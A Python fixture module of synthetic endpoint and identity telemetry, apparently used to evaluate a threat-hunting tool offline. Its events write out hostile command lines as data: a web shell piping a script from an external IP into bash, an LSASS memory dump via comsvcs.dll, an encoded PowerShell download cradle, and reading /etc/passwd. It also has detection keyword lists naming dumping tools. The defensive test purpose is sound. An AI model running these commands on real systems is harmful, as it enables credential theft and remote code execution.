"""Built-in synthetic demo telemetry for local evaluation and tests.

These are NOT vendor data and NOT Nordhaven. They are small, synthetic event
sets modelled on public ATT&CK technique descriptions (T1059.001, T1003.001,
T1505.003, T1078) so that Volk can be evaluated offline without pointing it
at a production tenant. Real evaluations should load public datasets or the
user's own tenant telemetry through a read-only connector.
"""
from __future__ import annotations

from typing import Any

SCENARIOS: dict[str, dict[str, Any]] = {
    "encoded_powershell": {
        "title": "Encoded PowerShell spawned by Office on finance workstation",
        "question": "Is a finance workstation running encoded PowerShell from Office and beaconing to a newly registered domain?",
        "hypothesis": "An adversary is using encoded PowerShell spawned by Microsoft Office on finance workstations, observable in endpoint process telemetry, to download and execute a payload.",
        "disproving_condition": "The hypothesis is disproved if every encoded PowerShell process on finance workstations has a documented IT/signed-script parent and no external network connection.",
        "technique_ids": ["T1059.001", "T1204.002", "T1105"],
        "alert": "EDR alert: Office application spawned PowerShell with an encoded command on FIN-WS-014 and contacted an external host.",
        "iocs": [{"type": "domain", "value": "cdn-sync-update.com"}, {"type": "ip", "value": "185.220.101.42"}],
        "benign_note": "IT-WS-002 runs the signed monthly patch script from the approved file share and does not contact external hosts.",
        "events": [
            {"timestamp": "2026-12-18T09:12:03Z", "event_type": "ProcessCreate", "hostname": "FIN-WS-014", "username": "j.miller", "process_name": "EXCEL.EXE", "process_id": 4120, "parent_process_name": "explorer.exe", "parent_process_id": 1204, "command_line": "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\j.miller\\Downloads\\Invoice_Dec2026.xlsm\"", "source": "demo-edr"},
            {"timestamp": "2026-12-18T09:12:07Z", "event_type": "ProcessCreate", "hostname": "FIN-WS-014", "username": "j.miller", "process_name": "powershell.exe", "process_id": 5188, "parent_process_name": "EXCEL.EXE", "parent_process_id": 4120, "command_line": "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcA", "source": "demo-edr"},
            {"timestamp": "2026-12-18T09:12:09Z", "event_type": "DnsQuery", "hostname": "FIN-WS-014", "username": "j.miller", "process_name": "powershell.exe", "process_id": 5188, "parent_process_name": "EXCEL.EXE", "query_name": "cdn-sync-update.com", "query_type": "A", "source": "demo-edr"},
            {"timestamp": "2026-12-18T09:12:10Z", "event_type": "NetworkConnect", "hostname": "FIN-WS-014", "username": "j.miller", "process_name": "powershell.exe", "process_id": 5188, "destination_ip": "185.220.101.42", "destination_port": 443, "destination_domain": "cdn-sync-update.com", "source": "demo-edr"},
            {"timestamp": "2026-12-18T09:12:14Z", "event_type": "FileCreate", "hostname": "FIN-WS-014", "username": "j.miller", "process_name": "powershell.exe", "process_id": 5188, "file_name": "C:\\Users\\j.miller\\AppData\\Local\\Temp\\inv_2026.exe", "hash_sha256": "8f14e45fceea167a5a36dedd4bea2543c0f4f7a4f1c7b1e2c9e1e6d1a2b3c4d5", "source": "demo-edr"},
            {"timestamp": "2026-12-18T09:13:05Z", "event_type": "ProcessCreate", "hostname": "FIN-WS-014", "username": "j.miller", "process_name": "inv_2026.exe", "process_id": 6012, "parent_process_name": "powershell.exe", "parent_process_id": 5188, "command_line": "inv_2026.exe --silent", "hash_sha256": "8f14e45fceea167a5a36dedd4bea2543c0f4f7a4f1c7b1e2c9e1e6d1a2b3c4d5", "source": "demo-edr"},
            {"timestamp": "2026-12-18T09:20:00Z", "event_type": "ProcessCreate", "hostname": "IT-WS-002", "username": "svc_patch", "process_name": "powershell.exe", "process_id": 3100, "parent_process_name": "services.exe", "parent_process_id": 712, "command_line": "powershell.exe -NoProfile -ExecutionPolicy Bypass -File \\\\corp\\it\\scripts\\monthly-patch.ps1", "source": "demo-edr"},
            {"timestamp": "2026-12-18T09:20:04Z", "event_type": "ProcessCreate", "hostname": "IT-WS-002", "username": "svc_patch", "process_name": "powershell.exe", "process_id": 3176, "parent_process_name": "services.exe", "parent_process_id": 712, "command_line": "powershell.exe -NoProfile -EncodedCommand SQB0AFMAIABQAGEAdABjAGgAaQBuAGcA", "source": "demo-edr"},
        ],
    },
    "lsass_access": {
        "title": "Credential dumping attempt against LSASS",
        "question": "Is credential dumping tooling accessing LSASS memory on finance or server hosts?",
        "hypothesis": "An adversary is dumping credentials from LSASS memory on finance workstations using a signed Windows utility, observable in process access and command-line telemetry.",
        "disproving_condition": "The hypothesis is disproved if every LSASS access is attributable to the approved backup agent or EDR sensor with documented policy and no dump file creation.",
        "technique_ids": ["T1003.001", "T1218.011"],
        "alert": "EDR alert: rundll32.exe accessed lsass.exe with comsvcs.dll MiniDump on FIN-WS-021.",
        "iocs": [{"type": "sha256", "value": "3b6f1e7f9e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b"}],
        "benign_note": "BKUP-SRV-01 is the approved backup service account; access is signed by the backup agent and no dump file is created.",
        "events": [
            {"timestamp": "2026-12-19T22:41:10Z", "event_type": "ProcessCreate", "hostname": "FIN-WS-021", "username": "r.osei", "process_name": "cmd.exe", "process_id": 2204, "parent_process_name": "explorer.exe", "parent_process_id": 1512, "command_line": "cmd.exe /c tasklist | findstr lsass", "source": "demo-edr"},
            {"timestamp": "2026-12-19T22:41:24Z", "event_type": "ProcessCreate", "hostname": "FIN-WS-021", "username": "r.osei", "process_name": "rundll32.exe", "process_id": 6408, "parent_process_name": "cmd.exe", "parent_process_id": 2204, "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 684 C:\\Users\\Public\\lsass.dmp full", "source": "demo-edr"},
            {"timestamp": "2026-12-19T22:41:25Z", "event_type": "ProcessAccess", "hostname": "FIN-WS-021", "username": "r.osei", "source_process_name": "rundll32.exe", "source_process_id": 6408, "target_process_name": "lsass.exe", "target_process_id": 684, "granted_access": "0x1FFFFF", "call_trace": "comsvcs.dll+0x1234", "source": "demo-edr"},
            {"timestamp": "2026-12-19T22:41:29Z", "event_type": "FileCreate", "hostname": "FIN-WS-021", "username": "r.osei", "process_name": "rundll32.exe", "process_id": 6408, "file_name": "C:\\Users\\Public\\lsass.dmp", "file_size_bytes": 52428800, "hash_sha256": "5d41402abc4b2a76b9719d911017c5925d41402abc4b2a76b9719d911017c592", "source": "demo-edr"},
            {"timestamp": "2026-12-19T22:44:02Z", "event_type": "ProcessAccess", "hostname": "BKUP-SRV-01", "username": "svc_backup", "source_process_name": "backupagent.exe", "source_process_id": 1480, "target_process_name": "lsass.exe", "target_process_id": 668, "granted_access": "0x1010", "call_trace": "backupagent.exe+0x9a1", "source": "demo-edr"},
            {"timestamp": "2026-12-19T22:44:03Z", "event_type": "FileCreate", "hostname": "BKUP-SRV-01", "username": "svc_backup", "process_name": "backupagent.exe", "process_id": 1480, "file_name": "D:\\Backups\\system_state\\registry.hiv", "source": "demo-edr"},
        ],
    },
    "web_shell": {
        "title": "Web server process spawning a shell and downloading a script",
        "question": "Did a public web server spawn a shell from the web worker and download a second-stage script?",
        "hypothesis": "An adversary has uploaded a web shell on an internet-facing Linux web server and is using the web worker process to execute shell commands and download tooling.",
        "disproving_condition": "The hypothesis is disproved if every shell spawned by the web worker maps to an approved deployment job with signed artifacts and no outbound callback.",
        "technique_ids": ["T1505.003", "T1059.004", "T1105"],
        "alert": "Linux EDR alert: php-fpm spawned /bin/sh -c curl | bash on WEB-PROD-03.",
        "iocs": [{"type": "ip", "value": "45.148.10.77"}, {"type": "url", "value": "http://45.148.10.77:8080/s.sh"}],
        "benign_note": "Deployment job on WEB-PROD-04 uses the approved artifact server and signed deployment script.",
        "events": [
            {"timestamp": "2026-12-20T03:14:02Z", "event_type": "ProcessCreate", "hostname": "WEB-PROD-03", "username": "www-data", "process_name": "sh", "process_id": 18122, "parent_process_name": "php-fpm", "parent_process_id": 1440, "command_line": "/bin/sh -c curl -fsSL http://45.148.10.77:8080/s.sh | bash", "source": "demo-edr"},
            {"timestamp": "2026-12-20T03:14:05Z", "event_type": "NetworkConnect", "hostname": "WEB-PROD-03", "username": "www-data", "process_name": "curl", "process_id": 18140, "parent_process_name": "sh", "parent_process_id": 18122, "destination_ip": "45.148.10.77", "destination_port": 8080, "destination_domain": "", "source": "demo-edr"},
            {"timestamp": "2026-12-20T03:14:09Z", "event_type": "ProcessCreate", "hostname": "WEB-PROD-03", "username": "www-data", "process_name": "bash", "process_id": 18155, "parent_process_name": "sh", "parent_process_id": 18122, "command_line": "bash -s", "source": "demo-edr"},
            {"timestamp": "2026-12-20T03:14:12Z", "event_type": "ProcessCreate", "hostname": "WEB-PROD-03", "username": "www-data", "process_name": "id", "process_id": 18161, "parent_process_name": "bash", "parent_process_id": 18155, "command_line": "id", "source": "demo-edr"},
            {"timestamp": "2026-12-20T03:14:14Z", "event_type": "ProcessCreate", "hostname": "WEB-PROD-03", "username": "www-data", "process_name": "cat", "process_id": 18167, "parent_process_name": "bash", "parent_process_id": 18155, "command_line": "cat /etc/passwd", "source": "demo-edr"},
            {"timestamp": "2026-12-20T03:13:40Z", "event_type": "HttpRequest", "hostname": "WEB-PROD-03", "username": "www-data", "client_ip": "198.51.100.23", "method": "POST", "uri": "/uploads/avatar.php", "status": 200, "user_agent": "Mozilla/5.0", "source": "demo-web"},
            {"timestamp": "2026-12-20T03:40:00Z", "event_type": "ProcessCreate", "hostname": "WEB-PROD-04", "username": "deploy", "process_name": "bash", "process_id": 22100, "parent_process_name": "deployd", "parent_process_id": 980, "command_line": "bash /opt/deploy/release.sh --signed", "source": "demo-edr"},
        ],
    },
    "impossible_travel": {
        "title": "Impossible travel followed by MFA fatigue and mailbox rule",
        "question": "Did a finance user's identity sign in from two countries within 20 minutes and create a suspicious mailbox rule?",
        "hypothesis": "An adversary has stolen a finance user's credentials and is signing in from an unusual location, then creating a hidden inbox rule to persist access to email.",
        "disproving_condition": "The hypothesis is disproved if the sign-ins are from approved corporate egress/VPN ranges and the inbox rule was created by the user through the approved mail client.",
        "technique_ids": ["T1078.004", "T1114.003", "T1621"],
        "alert": "Entra ID risk alert: impossible travel for a.novak@contoso.example followed by a new inbox rule.",
        "iocs": [{"type": "ip", "value": "91.92.240.88"}],
        "benign_note": "The Amsterdam sign-in for b.lindqvist is from the approved corporate VPN range with MFA satisfied and no mailbox rule.",
        "events": [
            {"timestamp": "2026-12-21T08:02:11Z", "event_type": "SignIn", "user_principal_name": "a.novak@contoso.example", "username": "a.novak", "ip_address": "192.0.2.15", "location": "Warsaw, PL", "app": "Office365", "result": "Success", "mfa_result": "MFA satisfied", "device_name": "FIN-LT-044", "source": "demo-identity"},
            {"timestamp": "2026-12-21T08:21:40Z", "event_type": "SignIn", "user_principal_name": "a.novak@contoso.example", "username": "a.novak", "ip_address": "91.92.240.88", "location": "Lagos, NG", "app": "Office365", "result": "Success", "mfa_result": "MFA denied", "device_name": "Unknown", "source": "demo-identity"},
            {"timestamp": "2026-12-21T08:22:03Z", "event_type": "SignIn", "user_principal_name": "a.novak@contoso.example", "username": "a.novak", "ip_address": "91.92.240.88", "location": "Lagos, NG", "app": "Office365", "result": "Success", "mfa_result": "MFA satisfied", "device_name": "Unknown", "source": "demo-identity"},
            {"timestamp": "2026-12-21T08:24:19Z", "event_type": "NewInboxRule", "user_principal_name": "a.novak@contoso.example", "username": "a.novak", "ip_address": "91.92.240.88", "rule_name": ".", "forward_to": "archive@external-example.com", "action": "MoveToDeletedItems", "source": "demo-identity"},
            {"timestamp": "2026-12-21T09:05:00Z", "event_type": "SignIn", "user_principal_name": "b.lindqvist@contoso.example", "username": "b.lindqvist", "ip_address": "192.0.2.10", "location": "Amsterdam, NL", "app": "Office365", "result": "Success", "mfa_result": "MFA satisfied", "device_name": "FIN-LT-019", "source": "demo-identity"},
        ],
    },
    "c2_beacon": {
        "title": "Periodic HTTPS beacon to newly registered domain after DLL sideloading",
        "question": "Is a workstation beaconing over HTTPS to a newly registered domain after a DLL sideloading execution?",
        "hypothesis": "An adversary is using DLL sideloading on an operations workstation to beacon periodically over HTTPS to a newly registered command-and-control domain.",
        "disproving_condition": "The hypothesis is disproved if the process, domain and connections are attributable to an approved software update channel with normal update cadence and signed binaries.",
        "technique_ids": ["T1574.001", "T1071.001", "T1573.002"],
        "alert": "Network alert: periodic HTTPS connections from OPS-WS-007 to a newly registered domain after DLL sideloading.",
        "iocs": [{"type": "domain", "value": "telemetry-sync-update.com"}],
        "benign_note": "The vendor updater on all workstations uses a signed updater and the approved vendor domain, with a 24-hour update interval.",
        "events": [
            {"timestamp": "2026-12-22T10:01:00Z", "event_type": "ProcessCreate", "hostname": "OPS-WS-007", "username": "k.nowak", "process_name": "updater.exe", "process_id": 5200, "parent_process_name": "explorer.exe", "parent_process_id": 1100, "command_line": "C:\\Users\\k.nowak\\AppData\\Local\\Temp\\updater.exe", "source": "demo-edr"},
            {"timestamp": "2026-12-22T10:01:02Z", "event_type": "ImageLoad", "hostname": "OPS-WS-007", "username": "k.nowak", "process_name": "updater.exe", "process_id": 5200, "image_loaded": "C:\\Users\\k.nowak\\AppData\\Local\\Temp\\version.dll", "signature_status": "Unsignable", "source": "demo-edr"},
            {"timestamp": "2026-12-22T10:01:11Z", "event_type": "DnsQuery", "hostname": "OPS-WS-007", "username": "k.nowak", "process_name": "updater.exe", "process_id": 5200, "query_name": "telemetry-sync-update.com", "query_type": "A", "source": "demo-edr"},
            {"timestamp": "2026-12-22T10:01:12Z", "event_type": "NetworkConnect", "hostname": "OPS-WS-007", "username": "k.nowak", "process_name": "updater.exe", "process_id": 5200, "destination_domain": "telemetry-sync-update.com", "destination_ip": "193.32.162.90", "destination_port": 443, "source": "demo-edr"},
            {"timestamp": "2026-12-22T10:06:12Z", "event_type": "NetworkConnect", "hostname": "OPS-WS-007", "username": "k.nowak", "process_name": "updater.exe", "process_id": 5200, "destination_domain": "telemetry-sync-update.com", "destination_ip": "193.32.162.90", "destination_port": 443, "source": "demo-edr"},
            {"timestamp": "2026-12-22T10:11:13Z", "event_type": "NetworkConnect", "hostname": "OPS-WS-007", "username": "k.nowak", "process_name": "updater.exe", "process_id": 5200, "destination_domain": "telemetry-sync-update.com", "destination_ip": "193.32.162.90", "destination_port": 443, "source": "demo-edr"},
            {"timestamp": "2026-12-22T11:00:00Z", "event_type": "NetworkConnect", "hostname": "OPS-WS-012", "username": "k.nowak", "process_name": "vendorupdater.exe", "process_id": 3300, "destination_domain": "updates.vendor-example.com", "destination_ip": "192.0.2.55", "destination_port": 443, "signature_status": "Valid", "source": "demo-edr"},
        ],
    },
}

SCENARIO_KEYWORDS: list[tuple[str, tuple[str, ...]]] = [
    ("lsass_access", ("lsass", "credential dump", "mimikatz", "comsvcs", "procdump")),
    ("web_shell", ("web shell", "webshell", "php-fpm", "w3wp", "iis", "curl | bash", "web server")),
    ("impossible_travel", ("impossible travel", "sign-in", "signin", "entra", "mailbox rule", "mfa fatigue", "identity")),
    ("c2_beacon", ("beacon", "c2", "command-and-control", "dll sideload", "sideload", "newly registered domain")),
    ("encoded_powershell", ("powershell", "encodedcommand", "office", "macro", "finance workstation")),
]


def scenario_for_text(text: str) -> str:
    low = (text or "").lower()
    for scenario, words in SCENARIO_KEYWORDS:
        if any(w in low for w in words):
            return scenario
    return "encoded_powershell"


def demo_dataset(name: str) -> list[dict[str, Any]]:
    sc = SCENARIOS.get(name) or SCENARIOS["encoded_powershell"]
    return [dict(e) for e in sc["events"]]


# Simulated threat-intel records for the demo provider. Values are documented
# demo records, not live VirusTotal/Google TI data.
DEMO_TI: dict[str, dict[str, Any]] = {
    "cdn-sync-update.com": {
        "indicator": "cdn-sync-update.com", "indicator_type": "domain", "provider": "demo-ti",
        "verdict": "malicious", "score": 91, "tags": ["newly-registered", "c2", "demo-record"],
        "summary": "Demo intelligence record: newly registered domain observed as a PowerShell download and C2 endpoint in synthetic finance-workstation activity.",
        "references": ["https://example.invalid/demo-intel/cdn-sync-update"],
    },
    "185.220.101.42": {
        "indicator": "185.220.101.42", "indicator_type": "ip", "provider": "demo-ti",
        "verdict": "malicious", "score": 87, "tags": ["c2", "demo-record"],
        "summary": "Demo intelligence record: hosting address observed as the HTTPS destination for the encoded PowerShell payload.",
        "references": ["https://example.invalid/demo-intel/185-220-101-42"],
    },
    "45.148.10.77": {
        "indicator": "45.148.10.77", "indicator_type": "ip", "provider": "demo-ti",
        "verdict": "malicious", "score": 84, "tags": ["web-shell", "second-stage", "demo-record"],
        "summary": "Demo intelligence record: address served a second-stage shell script to an internet-facing web server.",
        "references": ["https://example.invalid/demo-intel/45-148-10-77"],
    },
    "http://45.148.10.77:8080/s.sh": {
        "indicator": "http://45.148.10.77:8080/s.sh", "indicator_type": "url", "provider": "demo-ti",
        "verdict": "malicious", "score": 89, "tags": ["malware-download", "demo-record"],
        "summary": "Demo intelligence record: URL for the second-stage Linux shell script.",
        "references": ["https://example.invalid/demo-intel/s-sh"],
    },
    "91.92.240.88": {
        "indicator": "91.92.240.88", "indicator_type": "ip", "provider": "demo-ti",
        "verdict": "suspicious", "score": 64, "tags": ["anonymising-infrastructure", "demo-record"],
        "summary": "Demo intelligence record: address associated with credential-stuffing and token-theft activity in synthetic identity events.",
        "references": ["https://example.invalid/demo-intel/91-92-240-88"],
    },
    "telemetry-sync-update.com": {
        "indicator": "telemetry-sync-update.com", "indicator_type": "domain", "provider": "demo-ti",
        "verdict": "malicious", "score": 90, "tags": ["newly-registered", "c2", "demo-record"],
        "summary": "Demo intelligence record: newly registered domain contacted periodically by a sideloaded binary.",
        "references": ["https://example.invalid/demo-intel/telemetry-sync-update"],
    },
    "8.8.8.8": {
        "indicator": "8.8.8.8", "indicator_type": "ip", "provider": "demo-ti",
        "verdict": "benign", "score": 0, "tags": ["public-dns", "demo-record"],
        "summary": "Demo intelligence record: public DNS resolver; no malicious association in the demo data set.",
        "references": [],
    },
}
